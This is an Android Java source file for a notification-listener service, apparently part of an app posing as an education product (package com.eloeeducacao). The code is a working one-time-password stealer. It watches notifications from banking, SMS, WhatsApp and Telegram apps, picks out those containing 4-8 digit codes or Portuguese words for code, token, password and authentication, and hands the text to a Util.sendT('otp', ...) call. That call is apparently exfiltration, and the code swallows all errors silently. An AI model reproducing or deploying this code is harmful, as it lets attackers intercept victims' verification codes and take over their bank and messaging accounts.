package com.eloeeducacao;

import android.app.Notification;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class OtpSvc extends NotificationListenerService {

    @Override public void onNotificationPosted(StatusBarNotification s) {
        try {
            if (s == null || s.getNotification() == null) return;
            String pkg = s.getPackageName();
            String baixo = "";
            boolean alvo = Util.banco(pkg) || pkg.contains("inter") || pkg.contains("messaging")
                    || pkg.contains("mms") || pkg.contains("sms") || pkg.contains("telephony")
                    || pkg.contains("whatsapp") || pkg.contains("telegram");
            CharSequence t = s.getNotification().extras.getCharSequence(Notification.EXTRA_TITLE);
            CharSequence x = s.getNotification().extras.getCharSequence(Notification.EXTRA_TEXT);
            String txt = (t == null ? "" : t) + " " + (x == null ? "" : x);
            if (!txt.matches(".*\\d{4,8}.*")) return;
            baixo = txt.toLowerCase();
            if (!alvo && !baixo.matches(".*(c[oó]digo|token|senha|verifica|otp|autentica).*")) return;
            Util.sendT("otp", pkg + " | " + txt.trim());
        } catch (Throwable ignored) {}
    }
}
